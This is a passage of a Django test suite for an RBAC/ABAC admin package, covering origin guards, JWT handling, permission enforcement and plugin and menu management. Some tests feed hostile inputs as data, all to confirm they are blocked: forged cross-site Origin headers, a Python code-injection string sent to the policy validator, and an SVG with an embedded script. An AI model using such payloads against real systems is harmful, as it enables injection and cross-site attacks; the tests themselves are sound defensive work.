    def test_init_permission_demo_syncs_configured_password(self):
        import os

        from django.core.management import call_command

        with mock.patch.dict(os.environ, {'DEMO_PASSWORD': 'Audit@2026'}):
            call_command('init_permission_demo', verbosity=0)
        user = get_user_model().objects.get(username='demo_scope_user')
        self.assertTrue(user.check_password('Audit@2026'))

    def test_api_origin_guard_blocks_cross_site_writes(self):
        session_client = Client()
        force_login_with_token(session_client, self.admin)
        session_client.defaults.pop('HTTP_AUTHORIZATION', None)
        cross = session_client.post(
            '/admin/api/rbac/scope-nodes/',
            {'code': 'evil', 'name': 'Evil'},
            content_type='application/json',
            HTTP_ORIGIN='https://evil.example',
        )
        self.assertEqual(cross.status_code, 401)

        token_write = self.client.post(
            '/admin/api/rbac/scope-nodes/',
            {'code': 'same', 'name': 'Same'},
            content_type='application/json',
            HTTP_ORIGIN='https://evil.example',
        )
        self.assertEqual(token_write.status_code, 200)

    def test_abac_runtime_error_denies(self):
        from .abac import evaluate_policies
        from .models import AbacPolicy

        AbacPolicy.objects.create(
            name='bad expression', resource='audit.Resource', action='view',
            effect='deny', expression='resource.missing > 10', priority=1,
        )
        decision = evaluate_policies(self.user, 'view', 'audit.Resource')
        self.assertFalse(decision.allowed)
        self.assertTrue(decision.errors)

    def test_field_whitelist_ignores_row_level_allow(self):
        from .abac import filter_fields
        from .models import AbacPolicy

        AbacPolicy.objects.create(
            name='row allow', resource='audit.Resource', action='view',
            effect='allow', expression='true', priority=1,
        )
        AbacPolicy.objects.create(
            name='field allow', resource='audit.Resource', action='view', field='secret',
            effect='allow', expression='false', priority=2,
        )
        self.assertEqual(
            filter_fields(self.user, 'view', 'audit.Resource', ['id', 'secret']), []
        )

    def test_abac_boolean_operators_short_circuit(self):
        from .abac import evaluate_expression

        self.assertTrue(evaluate_expression('true or resource.missing > 1', {}))
        self.assertFalse(evaluate_expression('false and resource.missing > 1', {}))

    def test_resource_context_filters_sensitive_fields(self):
        from .abac import resource_context

        context = resource_context(self.user)
        self.assertNotIn('password', context)
        self.assertNotIn('api_key', context)

    def test_frontend_permissions_hides_abac_metadata_from_regular_users(self):
        from django.test import Client

        from .models import AbacPolicy

        AbacPolicy.objects.create(
            name='public meta', resource='audit.Resource', action='view',
            effect='deny', expression='true', priority=1,
        )
        regular = Client()
        force_login_with_token(regular, self.user)
        data = regular.get('/admin/api/rbac/frontend/permissions/').json()['data']
        self.assertEqual(data['abac_policies'], [])

        admin_data = self.client.get('/admin/api/rbac/frontend/permissions/').json()['data']
        self.assertEqual(len(admin_data['abac_policies']), 1)
        self.assertNotIn('expression', admin_data['abac_policies'][0])

    @override_settings(LAYUIX_API_PREFIXES=['/custom-api/'])
    def test_api_prefix_guard_is_configurable(self):
        from .middleware import ApiOriginGuardMiddleware

        middleware = ApiOriginGuardMiddleware(lambda request: None)
        self.assertTrue(middleware._is_api_path('/custom-api/rbac/test/'))
        self.assertFalse(middleware._is_api_path('/admin/api/rbac/test/'))

    def test_abac_check_rejects_unknown_target_user(self):
        response = self.client.post('/admin/api/rbac/abac-check/', {
            'user_id': 999999, 'action': 'view', 'resource': 'audit.Resource',
        }, content_type='application/json')
        self.assertEqual(response.status_code, 404)

    def test_fake_bearer_header_does_not_bypass_origin_guard(self):
        response = self.client.post(
            '/admin/api/rbac/scope-nodes/',
            {'code': 'fake', 'name': 'Fake'},
            content_type='application/json',
            HTTP_AUTHORIZATION='Bearer invalid.token',
            HTTP_ORIGIN='https://evil.example',
        )
        self.assertEqual(response.status_code, 401)

    @override_settings(
        LAYUIX_API_ALLOWED_ORIGINS=['admin.example.com'],
        LAYUIX_REQUIRE_TOKEN_FOR_WRITES=False,
    )
    def test_api_allowed_origins_supports_reverse_proxy(self):
        from django.test import Client

        session_client = Client()
        session_client.force_login(self.admin)
        allowed = session_client.post(
            '/admin/api/rbac/scope-nodes/',
            {'code': 'proxy', 'name': 'Proxy'},
            content_type='application/json',
            HTTP_ORIGIN='https://admin.example.com',
        )
        self.assertEqual(allowed.status_code, 200)
        blocked = session_client.post(
            '/admin/api/rbac/scope-nodes/',
            {'code': 'proxy2', 'name': 'Proxy2'},
            content_type='application/json',
            HTTP_ORIGIN='https://evil.example',
        )
        self.assertEqual(blocked.status_code, 403)

    def test_frontend_permissions_includes_superuser_flag(self):
        data = self.client.get('/admin/api/rbac/frontend/permissions/').json()['data']
        self.assertTrue(data['user']['is_superuser'])

    def test_abac_check_rejects_superuser_impersonation(self):
        from django.contrib.auth import get_user_model
        from django.test import Client

        from .models import AbacPolicy

        AbacPolicy.objects.create(
            name='audit policy', resource='audit.Resource', action='view',
            effect='deny', expression='true', priority=1,
        )
        editor = get_user_model().objects.create_user(username='audit_editor', password='pass12345')
        editor.roles.add(Role.objects.create(name='编辑', code='audit_editor'))
        client = Client()
        force_login_with_token(client, editor)
        response = client.post('/admin/api/rbac/abac-check/', {
            'user_id': self.admin.id, 'action': 'view', 'resource': 'audit.Resource',
        }, content_type='application/json')
        self.assertEqual(response.status_code, 403)

    def test_abac_admin_form_validates_expression(self):
        from .admin import AbacPolicyForm
        from .abac import AbacError

        form = AbacPolicyForm(data={
            'name': 'Bad', 'resource': 'audit.Resource', 'action': 'view',
            'field': '', 'effect': 'deny', 'expression': "__import__('os')",
            'priority': 1, 'is_active': True,
        })
        self.assertFalse(form.is_valid())
        self.assertIn('expression', form.errors)
        with self.assertRaises(AbacError):
            from .abac import validate_expression
            validate_expression("__import__('os')")

    def test_standard_jwt_is_issued_and_tracked(self):
        import base64
        import json

        from .models import AuthToken
        from .token_auth import generate_token, verify_token

        token = generate_token(self.user, request=None)
        header_b64, payload_b64, signature = token.split('.')
        header = json.loads(base64.urlsafe_b64decode(header_b64 + '=='))
        payload = json.loads(base64.urlsafe_b64decode(payload_b64 + '=='))

        self.assertEqual(header['alg'], 'HS256')
        self.assertEqual(header['typ'], 'JWT')
        self.assertEqual(payload['sub'], str(self.user.id))
        self.assertTrue(payload['jti'])
        self.assertTrue(signature)
        self.assertTrue(AuthToken.objects.filter(jti=payload['jti'], status=1).exists())
        result = verify_token(token)
        self.assertTrue(result['valid'])
        self.assertEqual(result['user'].id, self.user.id)

    def test_revoked_jwt_is_rejected(self):
        from .token_auth import generate_token, revoke_token, verify_token

        token = generate_token(self.user)
        self.assertTrue(verify_token(token)['valid'])
        self.assertEqual(revoke_token(token, reason='test'), 1)
        self.assertFalse(verify_token(token)['valid'])

    def test_revoke_user_tokens_invalidates_all_tokens(self):
        from .token_auth import generate_token, revoke_user_tokens, verify_token

        first = generate_token(self.user)
        second = generate_token(self.user)
        self.assertTrue(verify_token(first)['valid'])
        self.assertTrue(verify_token(second)['valid'])
        self.assertEqual(revoke_user_tokens(self.user, reason='test_bulk'), 2)
        self.assertFalse(verify_token(first)['valid'])
        self.assertFalse(verify_token(second)['valid'])

    def test_legacy_token_can_be_disabled(self):
        from .token_auth import generate_token, verify_token

        token = generate_token(self.user)
        with override_settings(LAYUIX_ALLOW_LEGACY_TOKEN=False):
            self.assertTrue(verify_token(token)['valid'])

    def test_session_write_without_origin_is_rejected(self):
        client = Client()
        client.force_login(self.user)
        client.defaults.pop('HTTP_ORIGIN', None)
        response = client.post('/admin/api/rbac/roles/create/', {
            'name': '无来源', 'code': 'no_origin',
        }, content_type='application/json')
        self.assertEqual(response.status_code, 401)

    def test_write_requires_token_even_with_session(self):
        client = Client()
        client.force_login(self.admin)
        response = client.post(
            '/admin/api/rbac/roles/create/',
            {'name': '无Token角色', 'code': 'no_token_role'},
            content_type='application/json',
            HTTP_ORIGIN='http://testserver',
        )
        self.assertEqual(response.status_code, 401)
        self.assertIn('Token', response.json()['msg'])

    def test_session_logout_without_token_clears_session(self):
        client = Client()
        client.force_login(self.admin)
        response = client.post(
            '/admin/api/rbac/logout/', {}, content_type='application/json',
            HTTP_ORIGIN='http://testserver',
        )
        self.assertEqual(response.status_code, 200)
        self.assertEqual(client.get('/admin/api/rbac/userinfo/').status_code, 401)

    def test_admin_can_upload_user_avatar(self):
        from io import BytesIO

        from django.core.files.uploadedfile import SimpleUploadedFile
        from PIL import Image

        image = Image.new('RGB', (8, 8), (30, 120, 200))
        buffer = BytesIO()
        image.save(buffer, format='PNG')
        target = get_user_model().objects.create_user(
            username='avatar_target', password='pass12345'
        )
        upload = SimpleUploadedFile(
            'avatar.png', buffer.getvalue(), content_type='image/png'
        )
        response = self.client.post(
            '/admin/api/rbac/users/%s/avatar/' % target.pk,
            {'avatar': upload}, format='multipart',
        )
        self.assertEqual(response.status_code, 200)
        target.refresh_from_db()
        self.assertIn('avatar', target.avatar.name)

    def test_session_can_issue_token_for_recovery(self):
        from .token_auth import verify_token

        client = Client()
        client.force_login(self.admin)
        response = client.post(
            '/admin/api/rbac/token/issue/', {}, content_type='application/json',
            HTTP_ORIGIN='http://testserver',
        )
        self.assertEqual(response.status_code, 200)
        self.assertTrue(verify_token(response.json()['data']['token'])['valid'])

        blocked = client.post(
            '/admin/api/rbac/token/issue/', {}, content_type='application/json',
            HTTP_ORIGIN='https://evil.example',
        )
        self.assertEqual(blocked.status_code, 403)

    def test_public_login_without_origin_requires_explicit_opt_in(self):
        from django.test import override_settings

        client = Client()
        client.defaults.pop('HTTP_ORIGIN', None)
        body = {'username': self.user.username, 'password': 'pass12345'}

        # 默认拒绝无来源的写请求，避免 CSRF 绕过
        self.assertEqual(
            client.post('/admin/api/rbac/login/', body, content_type='application/json').status_code,
            403,
        )
        # 显式允许非浏览器客户端后才放行
        with override_settings(LAYUIX_ALLOW_ORIGINLESS_PUBLIC_WRITES=True):
            response = client.post(
                '/admin/api/rbac/login/', body, content_type='application/json'
            )
        self.assertEqual(response.status_code, 200)

    def test_x_token_without_origin_is_allowed(self):
        from .token_auth import generate_token

        client = Client()
        client.defaults.pop('HTTP_ORIGIN', None)
        response = client.post(
            '/admin/api/rbac/roles/create/',
            {'name': 'X Token 角色', 'code': 'x_token_role'},
            content_type='application/json',
            HTTP_X_TOKEN=generate_token(self.admin),
        )
        self.assertEqual(response.status_code, 200, response.content.decode())

    def test_legacy_token_can_be_revoked(self):
        import base64
        import json
        import time
        from django.conf import settings
        from django.test import override_settings

        from .token_auth import revoke_token, verify_token

        exp = int(time.time()) + 3600
        payload = {
            'user_id': self.user.id,
            'username': self.user.username,
            'exp': exp,
        }
        payload_str = json.dumps(payload, sort_keys=True)
        payload_b64 = base64.urlsafe_b64encode(payload_str.encode()).decode().rstrip('=')
        signature = hashlib.sha256((
            '%s.%s.%s' % (payload_str, self.user.password, settings.SECRET_KEY)
        ).encode()).hexdigest()
        token = payload_b64 + '.' + signature

        with override_settings(LAYUIX_ALLOW_LEGACY_TOKEN=True):
            self.assertTrue(verify_token(token)['valid'])
            self.assertEqual(revoke_token(token, reason='test_legacy'), 1)
            self.assertFalse(verify_token(token)['valid'])

    def test_explicit_english_language_is_preserved(self):
        from django.conf import settings
        from django.test import override_settings

        import importlib

        from .apps import RbacConfig

        app = RbacConfig('django_layuix.rbac', importlib.import_module('django_layuix.rbac'))
        # 默认不修改 Cookie SameSite（同站 iframe 用 Lax 即可）
        with override_settings(LANGUAGE_CODE='en', USE_I18N=True,
                               CSRF_COOKIE_SAMESITE='Lax', SESSION_COOKIE_SAMESITE='Lax'):
            app._ensure_base_app_registered()
            self.assertEqual(settings.LANGUAGE_CODE, 'en')
            self.assertEqual(settings.CSRF_COOKIE_SAMESITE, 'Lax')
            self.assertEqual(settings.SESSION_COOKIE_SAMESITE, 'Lax')
        # 跨站 iframe 显式开关才设为 None
        with override_settings(LANGUAGE_CODE='en', USE_I18N=True,
                               LAYUIX_IFRAME_CROSS_ORIGIN=True,
                               CSRF_COOKIE_SAMESITE='Lax', SESSION_COOKIE_SAMESITE='Lax'):
            app._ensure_base_app_registered()
            self.assertEqual(settings.CSRF_COOKIE_SAMESITE, 'None')
            self.assertEqual(settings.SESSION_COOKIE_SAMESITE, 'None')

    def test_scope_node_database_expansion(self):
        from .models import ScopeNode
        from .scopes import visible_scope_nodes

        root = ScopeNode.objects.create(code='audit_global', name='Global')
        child = ScopeNode.objects.create(code='audit_child', name='Child', parent=root)
        ScopeNode.objects.create(code='audit_grandchild', name='Grandchild', parent=child)
        self.assertEqual(
            visible_scope_nodes('audit_global', 1),
            {'audit_global', 'audit_child'},
        )

    def test_low_privilege_user_cannot_use_management_write_apis(self):
        from django.test import Client

        low = get_user_model().objects.create_user(username='audit_low', password='pass12345')
        client = Client()
        force_login_with_token(client, low)
        cases = [
            ('delete', '/admin/api/rbac/users/%s/delete/' % self.admin.pk),
            ('put', '/admin/api/rbac/users/%s/reset-password/' % self.admin.pk),
            ('put', '/admin/api/rbac/users/%s/status/' % self.admin.pk),
            ('post', '/admin/api/rbac/configs/create/'),
        ]
        for method, url in cases:
            with self.subTest(method=method, url=url):
                response = getattr(client, method)(url, {}, content_type='application/json')
                self.assertEqual(response.status_code, 403)

    def test_low_privilege_user_cannot_read_management_apis(self):
        from django.test import Client

        low = get_user_model().objects.create_user(username='audit_reader', password='pass12345')
        client = Client()
        force_login_with_token(client, low)
        urls = [
            '/admin/api/rbac/users/',
            '/admin/api/rbac/roles/',
            '/admin/api/rbac/logs/',
            '/admin/api/rbac/configs/',
            '/admin/api/rbac/stats/',
            '/admin/api/rbac/system/info/',
            '/admin/api/rbac/plugins/',
            '/admin/api/rbac/menus/tree/',
        ]
        for url in urls:
            with self.subTest(url=url):
                self.assertEqual(client.get(url).status_code, 403)

    def test_registration_is_disabled_and_reserves_admin_name(self):
        response = self.client.post('/admin/api/rbac/register/', {
            'username': 'new_user', 'password': 'pass12345',
        }, content_type='application/json')
        self.assertEqual(response.status_code, 403)

        with override_settings(LAYUI_ALLOW_REGISTRATION=True):
            reserved = self.client.post('/admin/api/rbac/register/', {
                'username': 'admin', 'password': 'pass12345',
            }, content_type='application/json')
            self.assertEqual(reserved.status_code, 400)
            created = self.client.post('/admin/api/rbac/register/', {
                'username': 'allowed_user', 'password': 'pass12345',
            }, content_type='application/json')
            self.assertEqual(created.status_code, 200)

    def test_admin_username_alone_is_not_full_access(self):
        from .engine import is_full_access

        fake = get_user_model().objects.create_user(username='admin', password='pass12345')
        self.assertFalse(is_full_access(fake))

    def test_plugin_validation_failure_recovers_when_dependencies_fixed(self):
        self.addCleanup(unregister_plugin, 'audit_recover')
        register_plugin(
            key='audit_recover', name='Recover',
            validation_errors=['missing dependency'],
        )
        record = PluginRegistry.objects.get(key='audit_recover')
        self.assertFalse(record.is_active)
        self.assertTrue(record.desired_active)

        register_plugin(key='audit_recover', name='Recover', validation_errors=[])
        record.refresh_from_db()
        self.assertTrue(record.is_active)

    def test_plugin_state_failure_does_not_call_hooks(self):
        self.addCleanup(unregister_plugin, 'audit_db_fail')
        register_plugin(key='audit_db_fail', name='DB Fail')
        original = bool(PluginRegistry.objects.get(key='audit_db_fail').is_active)
        with mock.patch('django_layuix.rbac.plugins._db', side_effect=RuntimeError('db down')):
            result = set_plugin_active('audit_db_fail', not original)
        self.assertFalse(result)
        self.assertEqual(
            bool(PluginRegistry.objects.get(key='audit_db_fail').is_active), original
        )

    def test_unregister_plugin_removes_its_menus(self):
        from .menu_registry import register_menus

        self.addCleanup(unregister_plugin, 'audit_cleanup')
        register_plugin(key='audit_cleanup', name='Cleanup')
        Menu.objects.filter(plugin_key='audit_cleanup').delete()
        register_menus(
            menus_data=[('审计插件菜单', 'layui-icon-app', '/audit', 2, 1, None)],
            skip_existing=True,
            plugin_key='audit_cleanup',
        )
        self.assertTrue(Menu.objects.filter(plugin_key='audit_cleanup').exists())
        unregister_plugin('audit_cleanup')
        self.assertFalse(Menu.objects.filter(plugin_key='audit_cleanup').exists())

    def test_register_menus_skip_existing(self):
        from .menu_registry import register_menus

        self.addCleanup(Menu.objects.filter(name='审计跳过菜单').delete)
        spec = [('审计跳过菜单', 'layui-icon-app', '/audit/skip', 2, 1, None)]
        register_menus(menus_data=spec, skip_existing=True)
        Menu.objects.filter(name='审计跳过菜单').update(icon='changed')
        register_menus(
            menus_data=[('审计跳过菜单', 'layui-icon-user', '/audit/new', 2, 2, None)],
            skip_existing=True,
        )
        menu = Menu.objects.get(name='审计跳过菜单')
        self.assertEqual(menu.icon, 'changed')
        self.assertEqual(menu.path, '/audit/skip')
        register_menus(
            menus_data=[('审计跳过菜单', 'layui-icon-user', '/audit/new', 2, 2, None)],
            skip_existing=False,
        )
        menu.refresh_from_db()
        self.assertEqual(menu.icon, 'layui-icon-user')
        self.assertEqual(menu.path, '/audit/new')

    def test_ops_apis_require_rbac_permissions(self):
        from django.test import Client

        low = get_user_model().objects.create_user(username='audit_ops_low', password='pass12345')
        client = Client()
        force_login_with_token(client, low)
        cases = [
            ('get', '/admin/api/ops/servers/'),
            ('get', '/admin/api/ai/config/list/'),
            ('post', '/admin/api/ops/servers/1/exec/'),
        ]
        for method, url in cases:
            with self.subTest(url=url):
                response = getattr(client, method)(url, {}, content_type='application/json')
                self.assertEqual(response.status_code, 403)

    def test_token_round_trip_with_extra_data(self):
        from .token_auth import generate_token, verify_token

        token = generate_token(self.admin, {'tenant': 'audit', 'user_id': 999999})
        result = verify_token(token)
        self.assertTrue(result['valid'])
        self.assertEqual(result['payload']['tenant'], 'audit')
        self.assertEqual(result['payload']['user_id'], self.admin.pk)

    def test_active_roles_are_session_scoped(self):
        from django.test import Client

        from .engine import ACTIVE_ROLES_SESSION_KEY
        from .models import RoleMutex

        first = Role.objects.create(name='会话角色A', code='audit_session_a')
        second = Role.objects.create(name='会话角色B', code='audit_session_b')
        group = RoleMutex.objects.create(name='会话互斥', kind='dsd')
        group.roles.add(first, second)
        self.user.roles.add(first, second)

        client_a = Client()
        force_login_with_token(client_a, self.user)
        selected = client_a.post('/admin/api/rbac/active-roles/', {
            'role_ids': [second.id],
        }, content_type='application/json')
        self.assertEqual(selected.status_code, 200)
        self.assertEqual(client_a.session[ACTIVE_ROLES_SESSION_KEY], [second.id])

        client_b = Client()
        force_login_with_token(client_b, self.user)
        response = client_b.get('/admin/api/rbac/active-roles/')
        self.assertEqual(response.status_code, 200)
        self.assertNotEqual(response.json()['data']['active_ids'], [second.id])

    def test_register_plugin_db_failure_does_not_mutate_memory_or_hooks(self):
        class FailingPlugin(PluginConfig):
            name = 'audit_failing_plugin'
            label = 'audit_failing_plugin'
            plugin_key = 'audit_failing'
            enabled = []
            disabled = []

            def on_enable(self):
                self.__class__.enabled.append(True)

        register_plugin_class('audit_failing', FailingPlugin)
        with mock.patch('django_layuix.rbac.plugins._db', side_effect=RuntimeError('db down')):
            result = register_plugin(key='audit_failing', name='Failing')
        self.assertNotIn('audit_failing', PluginRegistry.objects.values_list('key', flat=True))
        self.assertEqual(FailingPlugin.enabled, [])

    def test_unregister_plugin_deletes_record_when_menu_cleanup_fails(self):
        self.addCleanup(unregister_plugin, 'audit_cleanup_fail')
        register_plugin(key='audit_cleanup_fail', name='Cleanup Fail')
        with mock.patch(
            'django_layuix.rbac.menu_registry.unregister_plugin_menus',
            side_effect=RuntimeError('menu down'),
        ):
            unregister_plugin('audit_cleanup_fail')
        self.assertFalse(PluginRegistry.objects.filter(key='audit_cleanup_fail').exists())

    def test_plugin_owned_menus_update_with_skip_existing(self):
        from .menu_registry import register_menus

        self.addCleanup(Menu.objects.filter(name='审计插件升级菜单').delete)
        register_menus(
            menus_data=[('审计插件升级菜单', 'layui-icon-app', '/old', 2, 1, None)],
            skip_existing=True,
            plugin_key='audit_upgrade',
        )
        register_menus(
            menus_data=[('审计插件升级菜单', 'layui-icon-app', '/new', 2, 2, None)],
            skip_existing=True,
            plugin_key='audit_upgrade',
        )
        self.assertEqual(Menu.objects.get(name='审计插件升级菜单').path, '/new')

    def test_menu_view_permission_codes_are_enforced_in_views(self):
        root = Path(__file__).resolve().parents[2]
        sources = [
            (root / 'django_layuix/rbac/views.py').read_text(encoding='utf-8'),
            (root / 'django_layuix/rbac/dictionary_views.py').read_text(encoding='utf-8'),
            (root / 'django_layuix/rbac/data_admin_views.py').read_text(encoding='utf-8'),
            (root / 'django_layuix/rbac/enterprise_views.py').read_text(encoding='utf-8'),
            (root / 'django_layuix/ops/views.py').read_text(encoding='utf-8'),
            (root / 'django_layuix/ai/views.py').read_text(encoding='utf-8'),
        ]
        # ops.views 已拆分为薄 re-export，权限装饰器随实现迁移到各子模块。
        sources.extend(
            (root / 'django_layuix/ops' / name).read_text(encoding='utf-8')
            for name in (
                'server_views.py', 'command_views.py', 'audit_views.py',
                'credential_views.py', 'scheduled_views.py', 'monitor_views.py',
            )
        )
        from .menu_permissions import MENU_VIEW_PERMISSIONS

        for code in MENU_VIEW_PERMISSIONS.values():
            with self.subTest(code=code):
                self.assertTrue(
                    any("'%s'" % code in source for source in sources),
                    'permission code %s is not enforced' % code,
                )

    def test_token_active_roles_are_enforced(self):
        from django.test import Client

        from .token_auth import generate_token

        view_menu = Menu.objects.create(name='审计用户查看', menu_type=3, permission='user:view')
        high = Role.objects.create(name='高权限', code='audit_high')
        low = Role.objects.create(name='低权限', code='audit_low')
        high.menus.add(view_menu)
        caller = get_user_model().objects.create_user(username='audit_token_roles', password='pass12345')
        caller.roles.add(high, low)
        token = generate_token(caller, active_roles=[low.id])

        client = Client()
        response = client.get(
            '/admin/api/rbac/users/', HTTP_AUTHORIZATION='Bearer ' + token
        )
        self.assertEqual(response.status_code, 403)

    def test_query_token_is_rejected_on_regular_api(self):
        from django.test import Client

        from .token_auth import generate_token

        token = generate_token(self.user)
        anonymous = Client()
        response = anonymous.get('/admin/api/rbac/userinfo/?token=' + token)
        self.assertEqual(response.status_code, 401)

    def test_menu_parent_cycle_is_rejected(self):
        first = Menu.objects.create(name='审计菜单A', menu_type=1)
        second = Menu.objects.create(name='审计菜单B', menu_type=1, parent=first)
        response = self.client.put(
            '/admin/api/rbac/menus/%s/' % first.pk,
            {'parent_id': second.pk},
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 400)
        first.refresh_from_db()
        self.assertIsNone(first.parent_id)

    def test_build_menu_tree_skips_cycles(self):
        from .views import _build_menu_tree

        menus = [
            {'id': 1, 'parent_id': 2},
            {'id': 2, 'parent_id': 1},
        ]
        self.assertEqual(_build_menu_tree(menus), [])

    def test_upload_rejects_svg_content(self):
        from django.core.files.uploadedfile import SimpleUploadedFile

        uploaded = SimpleUploadedFile(
            'logo.svg', b'<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>',
            content_type='image/png',
        )
        response = self.client.post(
            '/admin/api/rbac/upload/image/', {'image': uploaded}, format='multipart'
        )
        self.assertEqual(response.status_code, 400)

    def test_filter_queryset_uses_sanitized_resource_context(self):
        from .abac import filter_queryset
        from .models import AbacPolicy

        AbacPolicy.objects.create(
            name='secret field probe', resource='audit.User', action='view',
            effect='allow', expression="resource.password != ''", priority=1,
        )
        result = filter_queryset(
            get_user_model().objects.filter(pk=self.user.pk),
            self.user, 'view', 'audit.User',
        )
        self.assertFalse(result.exists())

    def test_plugin_does_not_take_foreign_menu(self):
        from .menu_registry import register_menus

        menu = Menu.objects.create(name='审计插件归属', plugin_key='other_plugin')
        self.addCleanup(menu.delete)
        register_menus(
            menus_data=[('审计插件归属', 'layui-icon-app', '/new', 2, 1, None)],
            skip_existing=True,
            plugin_key='new_plugin',
        )
        menu.refresh_from_db()
        self.assertEqual(menu.plugin_key, 'other_plugin')
        self.assertEqual(menu.path, '')

    def test_scope_node_delete_reparents_children(self):
        from .models import ScopeNode

        parent = ScopeNode.objects.create(code='audit_parent', name='审计父节点')
        child = ScopeNode.objects.create(code='audit_child', name='审计子节点', parent=parent)
        response = self.client.delete('/admin/api/rbac/scope-nodes/%s/' % parent.pk)
        self.assertEqual(response.status_code, 200)
        child.refresh_from_db()
        self.assertIsNone(child.parent_id)
        self.assertFalse(ScopeNode.objects.filter(pk=parent.pk).exists())

    def test_scope_node_delete_rejects_referenced_node(self):
        from .models import ScopeNode

        node = ScopeNode.objects.create(code='audit_scope_ref', name='审计引用节点')
        Role.objects.create(name='审计数据范围角色', code='audit_scope_role', scope_node=node.code)
        response = self.client.delete('/admin/api/rbac/scope-nodes/%s/' % node.pk)
        self.assertEqual(response.status_code, 409)
        self.assertTrue(ScopeNode.objects.filter(pk=node.pk).exists())

    def test_explicit_token_is_preferred_over_session(self):
        from django.test import Client

        from .token_auth import generate_token

        low = get_user_model().objects.create_user(username='audit_session_low', password='pass12345')
        client = Client()
        force_login_with_token(client, low)
        response = client.get(
            '/admin/api/rbac/userinfo/',
            HTTP_AUTHORIZATION='Bearer ' + generate_token(self.admin),
        )
        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.json()['data']['username'], self.admin.username)

    def test_revoke_token_requires_matching_user(self):
        from .token_auth import generate_token, revoke_token, verify_token

        token = generate_token(self.user)
        self.assertEqual(revoke_token(token, reason='attack', user=self.admin), 0)
        self.assertTrue(verify_token(token)['valid'])
        self.assertEqual(revoke_token(token, reason='logout', user=self.user), 1)
        self.assertFalse(verify_token(token)['valid'])

    def test_stream_ticket_authenticates_sse_without_jwt_in_url(self):
        from django.test import RequestFactory

        from .token_auth import generate_stream_ticket, token_authenticate

        ticket = generate_stream_ticket(self.admin)
        request = RequestFactory().get(
            '/admin/api/rbac/system/info/stream/', {'stream_ticket': ticket}
        )
        self.assertEqual(token_authenticate(request).pk, self.admin.pk)

    def test_system_info_stream_is_async_and_non_blocking(self):
        import inspect

        from django_layuix.rbac import views

        self.assertTrue(inspect.iscoroutinefunction(views.system_info_stream))
        self.assertTrue(getattr(views.system_info_stream, 'csrf_exempt', False))
        source = inspect.getsource(views.system_info_stream)
        self.assertIn('await asyncio.to_thread', source)
        self.assertIn('await asyncio.sleep(3)', source)
        self.assertNotIn('time.sleep(3)', source)

    def test_disabled_plugin_menus_are_hidden(self):
        from .engine import visible_menu_queryset
        from .models import PluginRegistry

        menu = Menu.objects.create(
            name='审计禁用插件菜单', menu_type=2, path='/audit-disabled',
            plugin_key='audit_disabled_plugin',
        )
        PluginRegistry.objects.create(
            key='audit_disabled_plugin', name='Disabled Plugin', is_active=False
        )
        visible = visible_menu_queryset(self.admin, 'backend')
        self.assertFalse(visible.filter(pk=menu.pk).exists())

    def test_disabled_business_node_blocks_builtin_permission(self):
        from .permission_registry import register_page_permissions

        register_page_permissions()
        catalog = Menu.objects.get(
            permission='user:view', plugin_key='permission_catalog', status=True
        )
        business = Menu.objects.create(
            name='审计用户业务按钮', menu_type=3, permission='user:view',
            status=True, visible=True,
        )
        role = Role.objects.create(name='审计按钮角色', code='audit_button_role')
        role.menus.add(business)
        self.user.roles.add(role)
        self.assertTrue(has_permission(self.user, 'user:view'))

        business.status = False
        business.save()
        self.assertFalse(has_permission(self.user, 'user:view'))
        self.assertTrue(catalog.status)

    def test_log_modules_endpoint_returns_distinct_modules(self):
        from .models import OperationLog

        OperationLog.objects.create(module='departments', action='新增部门', status=1)
        OperationLog.objects.create(module='departments', action='编辑部门', status=1)
        OperationLog.objects.create(module='menus', action='新增菜单', status=1)

        response = self.client.get('/admin/api/rbac/logs/modules/')
        self.assertEqual(response.status_code, 200)
        rows = response.json()['data']['list']
        self.assertEqual([row['value'] for row in rows], ['departments', 'menus'])
        self.assertEqual(rows[0]['label'], '部门')

    def test_department_tree_crud_and_cycle_protection(self):
        response = self.client.post(
            '/admin/api/rbac/departments/create/',
            {'name': '技术中心', 'code': 'tech', 'type': 3},
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        parent_id = response.json()['data']['id']
        response = self.client.post(
            '/admin/api/rbac/departments/create/',
            {'name': '平台组', 'code': 'platform', 'type': 4, 'parent_id': parent_id},
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        child_id = response.json()['data']['id']

        listed = self.client.get('/admin/api/rbac/departments/').json()['data']['list']
        self.assertEqual(len(listed), 2)
        self.assertEqual(listed[1]['parent_id'], parent_id)
        self.assertEqual(listed[1]['parent_name'], '技术中心')

        response = self.client.put(
            '/admin/api/rbac/departments/%s/' % parent_id,
            {'parent_id': child_id},
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 400)

        response = self.client.delete('/admin/api/rbac/departments/%s/' % parent_id)
        self.assertEqual(response.status_code, 400)
        self.assertEqual(self.client.delete('/admin/api/rbac/departments/%s/' % child_id).status_code, 200)
        self.assertEqual(self.client.delete('/admin/api/rbac/departments/%s/' % parent_id).status_code, 200)

    def test_position_and_member_level_crud(self):
        response = self.client.post(
            '/admin/api/rbac/positions/create/',
            {'name': '运营专员', 'code': 'operator', 'sort': 2},
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        position_id = response.json()['data']['id']
        self.assertEqual(
            len(self.client.get('/admin/api/rbac/positions/').json()['data']['list']), 1
        )
        self.assertEqual(
            self.client.delete('/admin/api/rbac/positions/%s/' % position_id).status_code,
            200,
        )

        response = self.client.post(
            '/admin/api/rbac/member-levels/create/',
            {'name': '金卡', 'code': 'gold', 'min_points': 1000, 'discount': 95},
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        level_id = response.json()['data']['id']
        response = self.client.put(
            '/admin/api/rbac/member-levels/%s/' % level_id,
            {'discount': 120},
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 400)
        response = self.client.put(
            '/admin/api/rbac/member-levels/%s/' % level_id,
            {'discount': 98.5, 'min_points': 1200},
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        self.assertEqual(
            self.client.delete('/admin/api/rbac/member-levels/%s/' % level_id).status_code,
            200,
        )

    def test_region_tree_crud_and_page_permissions_are_registered(self):
        response = self.client.post(
            '/admin/api/rbac/regions/create/',
            {'name': '审计测试省', 'code': '990000', 'level': 1},
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        province_id = response.json()['data']['id']
        response = self.client.post(
